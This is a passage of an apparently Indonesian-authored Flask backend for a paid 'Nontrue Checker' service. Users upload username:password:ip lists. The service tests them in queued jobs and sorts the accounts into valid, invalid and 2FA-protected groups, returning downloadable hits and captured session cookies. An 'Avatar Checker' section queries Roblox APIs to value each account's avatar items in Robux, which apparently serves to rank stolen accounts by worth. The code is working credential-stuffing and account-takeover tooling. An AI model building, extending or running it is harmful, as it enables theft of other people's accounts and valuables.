                             "cookie": e.get("cookie",""), "avatar_url": e.get("avatar_url","")} for e in v],
                "v_count": len(v), "i_count": len(iv),
            })

    # 2. Fallback ke file (survive server restart / logout lama)
    saved = _load_saved_cookie_jobs()
    user_data = saved.get(code)
    if not user_data:
        return jsonify({"job_id": None})
    history = user_data.get("history", [])
    if not history:
        return jsonify({"job_id": None})
    job = history[0]
    return jsonify({
        "job_id":  job.get("job_id"),
        "status":  "done",
        "total":   job.get("total", 0),
        "done":    job.get("total", 0),
        "valid":   job.get("valid", []),
        "v_count": len(job.get("valid", [])),
        "i_count": len(job.get("invalid", [])),
    })


@app.route("/api/cookie/history")
@login_required
def api_cookie_history():
    code = session.get("code", "")
    saved = _load_saved_cookie_jobs()
    user_data = saved.get(code, {})
    history = user_data.get("history", [])
    return jsonify([{
        "job_id":  h.get("job_id"),
        "ts":      h.get("ts", "-"),
        "total":   h.get("total", 0),
        "v_count": len(h.get("valid", [])),
        "i_count": len(h.get("invalid", [])),
    } for h in history])


@app.route("/api/cookie/history-download/<job_id>")
@login_required
def api_cookie_history_download(job_id):
    code = session.get("code", "")
    saved = _load_saved_cookie_jobs()
    user_data = saved.get(code, {})
    history = user_data.get("history", [])
    job = next((h for h in history if h.get("job_id") == job_id), None)
    if not job:
        return jsonify({"error": "Job tidak ditemukan"}), 404
    data = job.get("valid", [])
    if not data:
        return jsonify({"error": "Tidak ada cookie valid"}), 404
    ts   = job.get("ts", "-")
    text = _build_cookie_result_txt(data, len(job.get("invalid", [])), job.get("total", len(data)), ts)
    buf  = io.BytesIO(text.encode("utf-8"))
    buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name=f"valid_cookies_{job_id}.txt", mimetype="text/plain")



@app.route("/api/queue")
@login_required
def api_queue():
    with _jobs_lock:
        running = sum(1 for j in _jobs.values() if j.get("status") == "running")
    return jsonify({"queue": _queue_positions(), "running": running, "max": MAX_CHECKER_SLOTS})


@app.route("/api/start", methods=["POST"])
@login_required
def api_start():
    if "file" not in request.files:
        return jsonify({"error": "Tidak ada file"}), 400

    f       = request.files["file"]
    content = f.read().decode("utf-8", errors="ignore")
    lines   = content.splitlines()

    role       = session.get("role", "USER")
    n_browsers = 6
    max_wait   = 70
    max_retry  = 4

    accounts = parse_accounts_auto(lines)
    if not accounts:
        return jsonify({"error": "Tidak ada akun valid di file"}), 400

    # Jaga-jaga di server (frontend udah nanya user mau potong/ganti file duluan) —
    # tetep dibatasin di sini kalau ada yang manggil endpoint ini langsung.
    truncated_from = None
    if len(accounts) > MAX_NONTRUE_ACCOUNTS:
        truncated_from = len(accounts)
        accounts = accounts[:MAX_NONTRUE_ACCOUNTS]

    code     = session.get("code", "")
    username = session.get("username", "")
    job_id   = str(uuid.uuid4())[:8]

    # Semua key yang valid punya akses penuh & kuota cek tanpa batas.
    leftover_count = 0
    quota_reserved = 0
    codes_data  = _load_codes()
    entry       = codes_data.get(code.upper(), {})

    queue_position = None
    with _jobs_lock:
        # 1 key cuma boleh punya 1 job Nontrue Checker yang jalan/ngantri dalam satu
        # waktu — cegah user nge-submit dua kali (mis. klik dobel / buka 2 tab) sampai
        # nyangkut 2x antrian buat orang yang sama. Dicek di lock yang sama dengan
        # pembuatan job biar nggak race sama request lain yang barengan.
        if any(j.get("code") == code and j.get("status") in ("running", "queued")
               for j in _jobs.values()):
            return jsonify({"error": "Kamu masih punya proses checker yang jalan/ngantri. Tunggu sampai selesai dulu sebelum mulai yang baru."}), 409

        running = sum(1 for j in _jobs.values() if j.get("status") == "running")
        will_queue = running >= MAX_CHECKER_SLOTS
        _jobs[job_id] = {
            "status":    "queued" if will_queue else "running",
            "total":     len(accounts),
            "done":      0,
            "valid":     [], "invalid": [], "error": [], "vng": [], "valid_cookie": [],
            "email_2fa": [], "cross_2fa": [], "auth_2fa": [],
            "stop_flag": threading.Event(),
            "code":      code,
            "username":  username,
        }
        if will_queue:
            _jobs[job_id]["_pending_accounts"]   = accounts
            _jobs[job_id]["_pending_n_browsers"] = n_browsers
            _jobs[job_id]["_pending_max_wait"]   = max_wait
            _jobs[job_id]["_pending_max_retry"]  = max_retry
            _jobs[job_id]["_quota_reserved"]     = quota_reserved
            _jobs[job_id]["_quota_code"]         = code
    _user_last_job[code] = job_id

    if will_queue:
        with _checker_queue_lock:
            _checker_queue.append(job_id)
            queue_position = len(_checker_queue)
        _broadcast_queue_update()
    else:
        threading.Thread(
            target=run_job,
            args=(job_id, accounts, n_browsers, max_wait, max_retry),
            daemon=True,
        ).start()
    return jsonify({
        "job_id": job_id,
        "total":  len(accounts),
        "leftover_count": leftover_count,
        "leftover_job_id": job_id if leftover_count else None,
        "queued": will_queue,
        "queue_position": queue_position,
        "truncated_from": truncated_from,
    })


@app.route("/api/leftover/<job_id>")
@login_required
def api_leftover(job_id):
    with _leftover_lock:
        data = _leftover_files.get(job_id)
    if not data:
        return jsonify({"error": "Tidak ada sisa file"}), 404
    buf = io.BytesIO(data)
    buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name=f"sisa_akun_{job_id}.txt",
                     mimetype="text/plain")


@app.route("/api/stop/<job_id>", methods=["POST"])
@login_required
def api_stop(job_id):
    with _jobs_lock: job = _jobs.get(job_id)
    if not job:
        return jsonify({"error": "Job tidak ditemukan"}), 404

    if job.get("status") == "queued":
        _dequeue_job(job_id)
        _broadcast_queue_update()
        return jsonify({"ok": True, "done": 0, "remaining_count": 0,
                         "valid": 0, "invalid": 0, "error": 0, "vng": 0,
                         "valid_cookie": 0, "email": 0, "cross": 0, "auth": 0})

    job["stop_flag"].set()
    # Drain sisa akun dari queue yang belum diproses
    remaining = []
    task_q = job.get("task_q")
    if task_q:
        while not task_q.empty():
            try:
                item = task_q.get_nowait()
                u, p, ip = item[0], item[1], item[2] if len(item) > 2 else "0.0.0.0"
                remaining.append(f"{u}:{p}:{ip}")
            except Exception:
                break
    job["remaining"] = remaining
    done = job.get("done", 0)
    return jsonify({
        "ok": True,
        "done": done,
        "remaining_count": len(remaining),
        "valid":        len(job.get("valid",        [])),
        "invalid":      len(job.get("invalid",      [])),
        "error":        len(job.get("error",        [])),
        "vng":          len(job.get("vng",          [])),
        "valid_cookie": len(job.get("valid_cookie", [])),
        "email":        len(job.get("email_2fa",    [])),
        "cross":        len(job.get("cross_2fa",    [])),
        "auth":         len(job.get("auth_2fa",     [])),
    })


@app.route("/api/download/<job_id>/<result_type>")
@login_required
def api_download(job_id, result_type):
    if result_type not in ("valid", "invalid", "error", "vng", "valid_cookie", "remaining",
                           "email_2fa", "cross_2fa", "auth_2fa"):
        return jsonify({"error": "Tipe tidak valid"}), 400
    with _jobs_lock: job = _jobs.get(job_id)
    if not job: return jsonify({"error": "Job tidak ditemukan"}), 404

    if result_type == "remaining":
        data_lines = job.get("remaining", [])
        if not data_lines: return jsonify({"error": "Tidak ada sisa akun"}), 404
        buf = io.BytesIO("\n".join(data_lines).encode("utf-8"))
        buf.seek(0)
        return send_file(buf, as_attachment=True,
                         download_name=f"sisa_{job_id}.txt",
                         mimetype="text/plain")

    data = job.get(result_type, [])
    if not data: return jsonify({"error": "Tidak ada data"}), 404

    ts   = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    text = _build_nontrue_result_txt(data, result_type, ts)
    buf  = io.BytesIO(text.encode("utf-8"))
    buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name=f"{result_type}_{job_id}.txt",
                     mimetype="text/plain")


@app.route("/api/heartbeat", methods=["POST"])
@login_required
def api_heartbeat():
    _update_session(session.get("code", ""))
    return jsonify({"ok": True})


@app.route("/api/slot_status")
def api_slot_status():
    active = _count_active_users()
    return jsonify({"active": active, "max": MAX_ACTIVE_USERS, "full": active >= MAX_ACTIVE_USERS})


@app.route("/api/recent_activity")
def api_recent_activity():
    with _activity_lock:
        return jsonify(_activity_log[:12])


@app.route("/api/slots")
def api_slots():
    slots = []
    with _jobs_lock:
        snapshot = list(_jobs.items())
    for jid, j in snapshot:
        if j.get("status") == "running":
            slots.append({
                "username": j.get("username", "?"),
                "done":     j.get("done", 0),
                "total":    j.get("total", 0),
                "valid":    len(j.get("valid",   [])),
                "invalid":  len(j.get("invalid", [])),
                "error":    len(j.get("error",   [])),
            })
    return jsonify({"used": len(slots), "max": MAX_CHECKER_SLOTS, "slots": slots})


@app.route("/api/profile")
@login_required
def api_profile():
    code     = session.get("code", "")
    username = session.get("username", "")
    role     = session.get("role", "USER")
    entry    = _load_codes().get(code.upper(), {})

    remaining   = "Permanent"
    expires_str = "Tidak ada batas"
    status      = "active"
    exp = entry.get("expires_at")
    if exp:
        try:
            exp_dt = datetime.fromisoformat(exp)
            now    = datetime.now()
            expires_str = exp_dt.strftime("%d/%m/%Y %H:%M")
            if now > exp_dt:
                remaining = "Habis"; status = "expired"
            else:
                secs  = int((exp_dt - now).total_seconds())
                hours = secs // 3600
                mins  = (secs % 3600) // 60
                if hours >= 24:
                    remaining = f"{hours//24}h {hours%24}j {mins}m"
                else:
                    remaining = f"{hours}j {mins}m"
        except Exception:
            pass

    created_str = ""
    try:
        c = entry.get("created_at", "")
        if c: created_str = datetime.fromisoformat(c).strftime("%d/%m/%Y %H:%M")
    except Exception:
        pass

    masked = (code[:3] + "*" * max(0, len(code) - 3)) if code else "****"
    return jsonify({
        "username":     username,
        "role":         role,
        "code":         masked,
        "expires":      expires_str,
        "remaining":    remaining,
        "created":      created_str,
        "status":       status,
        "active_users": _count_active_users(),
        "max_users":    MAX_ACTIVE_USERS,
        "discord_webhook": entry.get("discord_webhook") or "",
    })


@app.route("/api/profile/webhook", methods=["POST"])
@login_required
def api_profile_webhook():
    code = session.get("code", "").upper()
    data = request.json or {}
    url  = (data.get("webhook") or "").strip()
    if url and not re.match(r'^https://(discord|discordapp)\.com/api/webhooks/\d+/[\w-]+$', url):
        return jsonify({"error": "URL webhook Discord tidak valid"}), 400
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Sesi tidak valid"}), 404
    codes[code]["discord_webhook"] = url or None
    _save_codes(codes)
    if url:
        _send_discord_webhook(url, content=f"✅ Webhook tersambung! Notifikasi progress Nontrue Checker **{session.get('username','')}** akan dikirim ke sini.")
    return jsonify({"ok": True})


@app.route("/api/spin/check")
def api_spin_check():
    code = request.args.get("code", "").upper() or session.get("code", "").upper()
    if not code:
        return jsonify({"can_spin": True})
    spin_data = _load_spin_data()
    entry = spin_data.get(code, {})
    today = datetime.now().strftime("%Y-%m-%d")
    if entry.get("last_spin") == today:
        return jsonify({"can_spin": False, "last_prize": entry.get("last_prize", "")})
    return jsonify({"can_spin": True})


@app.route("/api/spin", methods=["POST"])
def api_spin():
    weights   = [p["weight"] for p in SPIN_PRIZES]
    prize_idx = random.choices(range(len(SPIN_PRIZES)), weights=weights, k=1)[0]
    prize     = SPIN_PRIZES[prize_idx]
    spin_id   = (request.get_json(silent=True) or {}).get("spin_id", "")

    new_code = None
    username = None
    if prize["hours"] > 0:
        spin_data = _load_spin_data()
        next_id   = spin_data.get("next_tester", 1)
        username  = f"tester{next_id}"
        new_code  = _gen_code()

        # Simpan sebagai pending — belum aktif sampai slot tersedia
        pending = spin_data.get("pending", {})
        if spin_id:
            pending[spin_id] = {
                "code":     new_code,
                "username": username,
                "prize":    prize["label"],
                "emoji":    prize["emoji"],
                "hours":    prize["hours"],
                "won_at":   datetime.now().isoformat(),
            }

        recent = spin_data.get("recent_wins", [])
        recent.insert(0, {"user": username, "prize": prize["label"],
                          "ts": datetime.now().strftime("%d/%m %H:%M")})
        spin_data["next_tester"] = next_id + 1
        spin_data["recent_wins"] = recent[:10]
        spin_data["pending"]     = pending
        _save_spin_data(spin_data)

    return jsonify({
        "prize_idx": prize_idx,
        "prize":     prize["label"],
        "emoji":     prize["emoji"],
        "hours":     prize["hours"],
        "code":      new_code,
        "username":  username,
    })


@app.route("/api/spin/pending")
def api_spin_pending():
    spin_id   = request.args.get("spin_id", "")
    if not spin_id:
        return jsonify({"pending": False})
    spin_data = _load_spin_data()
    entry     = spin_data.get("pending", {}).get(spin_id)
    if not entry:
        return jsonify({"pending": False})
    active = _count_active_users()
    return jsonify({
        "pending":        True,
        "code":           entry["code"],
        "username":       entry["username"],
        "prize":          entry["prize"],
        "emoji":          entry["emoji"],
        "hours":          entry["hours"],
        "slot_available": active < MAX_ACTIVE_USERS,
        "active":         active,
        "max":            MAX_ACTIVE_USERS,
    })


@app.route("/api/spin/activate", methods=["POST"])
def api_spin_activate():
    spin_id = (request.get_json(silent=True) or {}).get("spin_id", "")
    if not spin_id:
        return jsonify({"error": "spin_id required"}), 400
    active = _count_active_users()
    if active >= MAX_ACTIVE_USERS:
        return jsonify({"error": "slot_full", "active": active, "max": MAX_ACTIVE_USERS}), 400
    spin_data = _load_spin_data()
    pending   = spin_data.get("pending", {})
    entry     = pending.get(spin_id)
    if not entry:
        return jsonify({"error": "not_found"}), 404
    codes = _load_codes()
    codes[entry["code"]] = {
        "username":   entry["username"],
        "created_at": entry.get("won_at", datetime.now().isoformat()),
        "expires_at": (datetime.now() + timedelta(hours=entry["hours"])).isoformat(),
        "active":     True,
    }
    _save_codes(codes)
    del pending[spin_id]
    spin_data["pending"] = pending
    _save_spin_data(spin_data)
    return jsonify({"ok": True, "code": entry["code"], "username": entry["username"]})


@app.route("/api/spin/recent")
def api_spin_recent():
    data = _load_spin_data()
    return jsonify({"winners": data.get("recent_wins", [])})


@app.route("/api/my-job")
@login_required
def api_my_job():
    code = session.get("code", "")

    # 1. Cek in-memory dulu
    job_id = _user_last_job.get(code)
    if job_id:
        with _jobs_lock:
            job = _jobs.get(job_id)
        if job:
            valid        = job.get("valid",        [])
            invalid      = job.get("invalid",      [])
            error        = job.get("error",        [])
            vng          = job.get("vng",          [])
            valid_cookie = job.get("valid_cookie", [])
            queue_position = None
            if job.get("status") == "queued":
                with _checker_queue_lock:
                    if job_id in _checker_queue:
                        queue_position = _checker_queue.index(job_id) + 1
            return jsonify({
                "job_id":       job_id,
                "status":       job.get("status"),
                "queue_position": queue_position,
                "total":        job.get("total", 0),
                "done":         job.get("done",  0),
                "valid":        [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VALID"}        for e in valid],
                "invalid":      [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"INVALID"}      for e in invalid],
                "error":        [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"ERROR"}        for e in error],
                "vng":          [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VNG"}          for e in vng],
                "valid_cookie": [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VALID_COOKIE","cookie":e.get("cookie","")} for e in valid_cookie],
            })

    # 2. Fallback ke file (survive server restart)
    saved     = _load_saved_jobs()
    user_data = saved.get(code)
    if not user_data:
        return jsonify({"job_id": None})
    history = user_data.get("history", [])
    if not history:
        return jsonify({"job_id": None})
    job = history[0]  # most recent
    return jsonify({
        "job_id":  job.get("job_id"),
        "status":  "done",
        "total":   job.get("total", 0),
        "done":    job.get("total", 0),
        "valid":        job.get("valid",        []),
        "invalid":      job.get("invalid",      []),
        "error":        job.get("error",        []),
        "vng":          job.get("vng",          []),
        "valid_cookie": job.get("valid_cookie", []),
    })


@app.route("/api/history")
@login_required
def api_history():
    code      = session.get("code", "")
    entry     = _load_codes().get(code.upper(), {})
    if not _has_nontrue_access(session.get("username", ""), entry):
        return jsonify({"error": "Fitur History belum diaktifkan untuk akunmu."}), 403
    saved     = _load_saved_jobs()
    user_data = saved.get(code, {})
    history   = user_data.get("history", [])
    return jsonify([{
        "job_id":    h.get("job_id"),
        "ts":        h.get("ts", "-"),
        "total":     h.get("total", 0),
        "v_count":   len(h.get("valid",        [])),
        "i_count":   len(h.get("invalid",      [])),
        "e_count":   len(h.get("error",        [])),
        "vng_count": len(h.get("vng",          [])),
        "vc_count":  len(h.get("valid_cookie", [])),
        "email_count": len(h.get("email_2fa",  [])),
        "cross_count": len(h.get("cross_2fa",  [])),
        "auth_count":  len(h.get("auth_2fa",   [])),
    } for h in history])


@app.route("/api/history-download/<job_id>/<result_type>")
@login_required
def api_history_download(job_id, result_type):
    if result_type not in ("valid", "invalid", "error", "vng", "valid_cookie", "email_2fa", "cross_2fa", "auth_2fa"):
        return jsonify({"error": "Tipe tidak valid"}), 400
    code      = session.get("code", "")
    entry     = _load_codes().get(code.upper(), {})
    if not _has_nontrue_access(session.get("username", ""), entry):
        return jsonify({"error": "Fitur History belum diaktifkan untuk akunmu."}), 403
    saved     = _load_saved_jobs()
    user_data = saved.get(code, {})
    history   = user_data.get("history", [])
    job       = next((h for h in history if h.get("job_id") == job_id), None)
    if not job:
        return jsonify({"error": "Job tidak ditemukan"}), 404
    data = job.get(result_type, [])
    if not data:
        return jsonify({"error": "Tidak ada data"}), 404
    ts   = job.get("ts", "-")
    text = _build_nontrue_result_txt(data, result_type, ts)
    buf  = io.BytesIO(text.encode("utf-8"))
    buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name=f"{result_type}_{job_id}.txt",
                     mimetype="text/plain")


# ── Global Chat ─────────────────────────────────────────────────
_chat_messages = []   # max 80 pesan terakhir
_chat_lock     = threading.Lock()
MAX_CHAT_MSG   = 80
MAX_MSG_LEN    = 300

@app.route("/api/chat/history")
@login_required
def api_chat_history():
    with _chat_lock:
        return jsonify(list(_chat_messages))

@socketio.on("chat_send")
def on_chat_send(data):
    username = session.get("username")
    if not username:
        return
    text = (data.get("text") or "").strip()[:MAX_MSG_LEN]
    if not text:
        return
    msg = {
        "user": username,
        "role": session.get("role", "USER"),
        "text": text,
        "ts":   datetime.now().strftime("%H:%M"),
    }
    with _chat_lock:
        _chat_messages.append(msg)
        if len(_chat_messages) > MAX_CHAT_MSG:
            _chat_messages.pop(0)
    socketio.emit("chat_msg", msg)

# ══════════════════════════════════════════════════════════════
#  AVATAR CHECKER  (Roblox API, tanpa Selenium)
# ══════════════════════════════════════════════════════════════
_ava_jobs      = {}
_ava_jobs_lock = threading.Lock()

_RBX_USERS_URL  = "https://users.roblox.com/v1/usernames/users"
_RBX_AVATAR_URL = "https://avatar.roblox.com/v1/users/{}/avatar"
_RBX_THUMB_URL  = "https://thumbnails.roblox.com/v1/assets"

def _rbx_resolve_ids(usernames: list) -> dict:
    result = {}
    for i in range(0, len(usernames), 100):
        batch = usernames[i:i+100]
        try:
            r = _rq.post(_RBX_USERS_URL,
                json={"usernames": batch, "excludeBannedUsers": False},
                timeout=15, verify=False)
            if r.status_code == 200:
                for item in r.json().get("data", []):
                    result[item["requestedUsername"].lower()] = item["id"]
        except:
            pass
        time.sleep(0.3)
    return result

def _rbx_get_avatar_assets(user_id: int) -> list:
    """Returns list of {id, name} from user's full avatar (includes all items + names)."""
    try:
        r = _rq.get(_RBX_AVATAR_URL.format(user_id), timeout=10, verify=False)
        if r.status_code == 200:
            return [{"id": a["id"], "name": a.get("name", "Unknown")}
                    for a in r.json().get("assets", [])]
    except:
        pass
    return []

_econ_rate_lock = threading.Lock()
_econ_last_t    = [0.0]
_ECON_MIN_GAP   = 2.0  # 1 request per 2 detik — aman dari rate limit Roblox
_price_cache    = {}   # {asset_id: price_info} — cache dalam sesi server

def _get_econ_one(aid: int) -> dict:
    """Satu request ke economy v2, dengan cache + global rate limiter + retry 429."""
    # Cek cache dulu
    if aid in _price_cache:
        return _price_cache[aid]

    # Rate limiter global — satu request per _ECON_MIN_GAP detik
    with _econ_rate_lock:
        gap = time.time() - _econ_last_t[0]
        if gap < _ECON_MIN_GAP:
            time.sleep(_ECON_MIN_GAP - gap)
        _econ_last_t[0] = time.time()

    for attempt in range(4):
        try:
            r = _rq.get(f"https://economy.roblox.com/v2/assets/{aid}/details",
                        timeout=12, verify=False)
            if r.status_code == 200:
                d    = r.json()
                coll = d.get("CollectiblesItemDetails") or {}
                is_for_sale = bool(d.get("IsForSale")) or bool(coll.get("IsForSale"))
                is_lim      = bool(d.get("IsLimited")) or bool(coll.get("IsLimited"))
                info = {
                    "id":          aid,
                    "price":       d.get("PriceInRobux") or 0,
                    "is_for_sale": is_for_sale,
                    "is_off_sale": not is_for_sale and not is_lim,
                    "is_limited":  is_lim,
                    "is_lim_u":    bool(d.get("IsLimitedUnique")),
                }
                # Cache hasil sukses
                _price_cache[aid] = info
                return info
            elif r.status_code == 429:
                # Tunggu lebih lama tiap retry
                time.sleep(30.0 * (attempt + 1))
                continue
            else:
                break
        except:
            time.sleep(2.0)
            break
    return {"id": aid, "price": 0, "is_for_sale": False, "is_off_sale": False, "is_limited": False, "is_lim_u": False}

def _rbx_batch_prices(asset_ids: list) -> dict:
    """Returns {asset_id: price_info} via economy.roblox.com/v2 dengan rate limiter global."""
    if not asset_ids:
        return {}
    result = {}
    # Sequential agar rate limiter global efektif
    for aid in asset_ids:
        p = _get_econ_one(aid)
        result[p["id"]] = p
    return result

def _rbx_thumbnails(asset_ids: list) -> dict:
    if not asset_ids:
        return {}
    try:
        ids_str = ",".join(str(x) for x in asset_ids[:100])
        url = f"{_RBX_THUMB_URL}?assetIds={ids_str}&format=Png&isCircular=false&size=150x150"
        r = _rq.get(url, timeout=10, verify=False)
        if r.status_code == 200:
            return {d["targetId"]: d.get("imageUrl","") for d in r.json().get("data",[])}
    except:
        pass
    return {}

def _is_berobux(price_info: dict) -> bool:
    if price_info.get("is_limited") or price_info.get("is_lim_u"):
        return True
    return (price_info.get("price") or 0) > 0

def _parse_usernames_only(lines: list) -> list:
    seen, result = set(), []
    block_u = None
    for raw in lines:
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        low = line.lower()
        if low.startswith("username:"):
            block_u = line.split(":", 1)[1].strip()
            if block_u and block_u.lower() not in seen:
                seen.add(block_u.lower()); result.append(block_u)
            block_u = None; continue
        if low.startswith("password:") or low.startswith("ip:"):
            continue
        # Remove numbered prefix
        line = re.sub(r"^\s*\d+[\.\)\-]\s*", "", line).strip()
        if not line:
            continue
        # Extract first field from any separator
        if ":" in line:
            u = line.split(":")[0].strip()
        elif "|" in line:
            u = line.split("|")[0].strip()
        else:
            u = line.split()[0].strip()
        if u and u.lower() not in seen:
            seen.add(u.lower()); result.append(u)
    return result

def _rbx_prices_bulk_fast(asset_ids: list) -> dict:
    """Batch price fetch via catalog POST (50/req). Falls back to economy v2 for misses."""
    if not asset_ids:
        return {}
    # Already cached?
    missing = [aid for aid in asset_ids if aid not in _price_cache]
    if not missing:
        return {aid: _price_cache[aid] for aid in asset_ids if aid in _price_cache}

    result = {}

    # Ambil CSRF token (coba auth endpoint, fallback ke catalog probe)
    csrf = ""
    try:
        csrf_r = _rq.post("https://auth.roblox.com/v2/logout", timeout=5, verify=False)
        csrf   = csrf_r.headers.get("x-csrf-token", "")
    except:
        pass
    if not csrf:
        try:
            probe = _rq.post(
                "https://catalog.roblox.com/v1/catalog/items/details",
                json={"items": [{"itemType": "Asset", "id": 1}]},
                timeout=5, verify=False,
            )
            csrf = probe.headers.get("x-csrf-token", "")
        except:
            pass

    # Catalog batch — selalu dijalankan (tidak di-gate csrf kosong)
    # 403 per-batch akan dapat CSRF baru otomatis
    for i in range(0, len(missing), 50):
        batch = missing[i:i+50]
        try:
            headers = {"x-csrf-token": csrf} if csrf else {}
            r = _rq.post(
                "https://catalog.roblox.com/v1/catalog/items/details",
                json={"items": [{"itemType": "Asset", "id": int(a)} for a in batch]},
                headers=headers,
                timeout=15, verify=False,
            )
            if r.status_code == 403:
                csrf = r.headers.get("x-csrf-token", csrf)
                r = _rq.post(
                    "https://catalog.roblox.com/v1/catalog/items/details",
                    json={"items": [{"itemType": "Asset", "id": int(a)} for a in batch]},
                    headers={"x-csrf-token": csrf},
                    timeout=15, verify=False,
                )
            if r.status_code == 200:
                for item in r.json().get("data", []):
                    aid       = item.get("id")
                    restr     = item.get("itemRestrictions", [])
                    is_lim    = "Limited" in restr or "LimitedUnique" in restr
                    raw_price = item.get("price")
                    ps        = (item.get("priceStatus") or "").strip()
                    ps_l      = ps.lower()
                    istats    = item.get("itemStatus") or []
                    # case-insensitive off-sale check (Roblox kadang return variasi berbeda)
                    is_off    = (
                        "offsale" in ps_l or "purchasedisabled" in ps_l or
                        any("offsale" in s.lower() or "purchasedisabled" in s.lower()
                            for s in istats)
                    )

                    # price null/0 tanpa status jelas → ekonomy v2 lebih akurat
                    if (raw_price is None or (raw_price == 0 and "free" not in ps_l)) and not is_off and not is_lim:
                        continue

                    # price:1 tanpa off-sale/limited indicator → sering placeholder off-sale,
                    # kirim ke economy v2 untuk verifikasi IsForSale yang akurat
                    if raw_price == 1 and not is_off and not is_lim:
                        continue

                    price = raw_price if raw_price is not None else 0
                    info  = {
                        "id":          aid,
                        "price":       price,
                        "is_for_sale": (price > 0) or (ps == "Free"),
                        "is_off_sale": is_off,
                        "is_limited":  is_lim,
                        "is_lim_u":    "LimitedUnique" in restr,
                    }
                    result[aid] = info
                    _price_cache[aid] = info
        except:
            pass
        time.sleep(0.15)

    # Economy v2 fallback — serial dengan retry 429, untuk item yang catalog lewatkan
    still_missing = [aid for aid in missing if aid not in result]
    if still_missing:
        def _econ_fast(aid):
            try:
                r = _rq.get(f"https://economy.roblox.com/v2/assets/{aid}/details",
                            timeout=10, verify=False)
                if r.status_code == 200:
                    d    = r.json()
                    coll = d.get("CollectiblesItemDetails") or {}
                    is_for_sale = bool(d.get("IsForSale")) or bool(coll.get("IsForSale"))
                    is_lim      = bool(d.get("IsLimited")) or bool(coll.get("IsLimited"))
                    price       = d.get("PriceInRobux")

                    # v2 null price + for sale → coba v1 (lebih andal untuk clothing)
                    if price is None and is_for_sale and not is_lim:
                        try:
                            r1 = _rq.get(f"https://economy.roblox.com/v1/assets/{aid}/details",
                                          timeout=10, verify=False)
                            if r1.status_code == 200:
                                price = r1.json().get("PriceInRobux")
                        except Exception:
                            pass

                    info = {
                        "id":          aid,
                        "price":       price or 0,
                        "is_for_sale": is_for_sale,
                        "is_off_sale": not is_for_sale and not is_lim,
                        "is_limited":  is_lim,
                        "is_lim_u":    bool(d.get("IsLimitedUnique")),
                    }
                    _price_cache[aid] = info
                    return info
            except Exception:
                pass
            return {"id": aid, "price": 0, "is_for_sale": False, "is_off_sale": False, "is_limited": False, "is_lim_u": False}

        with concurrent.futures.ThreadPoolExecutor(max_workers=3) as ex:
            futs = {ex.submit(_econ_fast, aid): aid for aid in still_missing}
            done_futs, _ = concurrent.futures.wait(futs, timeout=30)
            for fut in done_futs:
                try:
                    info = fut.result()
                    if info:
                        result[info["id"]] = info
                except Exception:
                    pass

    # Also include items already cached
    for aid in asset_ids:
        if aid not in result and aid in _price_cache:
            result[aid] = _price_cache[aid]

    return result


def _run_ava_job(job_id: str, usernames: list):
    job = _ava_jobs[job_id]
    total = len(usernames)
    job.update({"status": "running", "total": total, "done": 0,
                "results": [], "berobux_accs": [], "free_accs": [], "error_accs": []})

    # Phase 1: resolve all usernames in bulk
    socketio.emit("ava_status", {"job_id": job_id, "msg": f"Resolving {total} username..."})
    uid_map = _rbx_resolve_ids(usernames)

    # Phase 2: fetch avatar assets for all found users in parallel
    socketio.emit("ava_status", {"job_id": job_id, "msg": "Mengambil data avatar..."})
    assets_map  = {}
    assets_lock = threading.Lock()

    def _fetch_assets(uname):
        uid = uid_map.get(uname.lower())
        if uid:
            asts = _rbx_get_avatar_assets(uid)
            with assets_lock:
                assets_map[uname.lower()] = asts

    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        futs = [ex.submit(_fetch_assets, u) for u in usernames if uid_map.get(u.lower())]
        concurrent.futures.wait(futs, timeout=120)

    # Phase 3: collect unique asset IDs, prefetch prices + thumbnails once
    all_ids     = list({a["id"] for asts in assets_map.values() for a in asts})
    thumb_cache = {}
    if all_ids:
        socketio.emit("ava_status", {"job_id": job_id,
                                     "msg": f"Mengambil harga {len(all_ids)} item unik..."})
        _rbx_prices_bulk_fast(all_ids)

        socketio.emit("ava_status", {"job_id": job_id, "msg": "Mengambil thumbnail..."})
        for i in range(0, len(all_ids), 100):
            thumb_cache.update(_rbx_thumbnails(all_ids[i:i+100]))

    # Phase 4: process each account using cached data — no per-account API calls
    socketio.emit("ava_status", {"job_id": job_id, "msg": f"Memproses {total} akun..."})
    for idx, username in enumerate(usernames):
        if job.get("stop"):
            break

        user_id = uid_map.get(username.lower())
        entry = {
            "username": username, "user_id": user_id, "found": bool(user_id),
            "items": [], "berobux_count": 0, "free_count": 0, "total_robux": 0,
        }

        if user_id:
            avatar_assets = assets_map.get(username.lower(), [])
            if avatar_assets:
                ids    = [a["id"] for a in avatar_assets]
                prices = _rbx_batch_prices(ids)  # instant — all cached from phase 3
                for asset in avatar_assets:
                    aid   = asset["id"]
                    pinfo = prices.get(aid, {"price": 0, "is_limited": False, "is_lim_u": False})
                    is_rbx = _is_berobux(pinfo)
                    price  = pinfo.get("price", 0)
                    is_lim = pinfo.get("is_limited") or pinfo.get("is_lim_u")
                    entry["items"].append({
                        "id":          aid,
                        "name":        asset.get("name", "Unknown"),
                        "price":       price,
                        "is_berobux":  is_rbx,
                        "is_limited":  bool(is_lim),
                        "is_off_sale": bool(pinfo.get("is_off_sale", False)),
                        "thumb":       thumb_cache.get(aid, ""),
                    })
                    if is_rbx:
                        entry["berobux_count"] += 1
                        entry["total_robux"]   += price
                    else:
                        entry["free_count"] += 1

        with _ava_jobs_lock:
            job["results"].append(entry)
            if entry["berobux_count"] > 0:
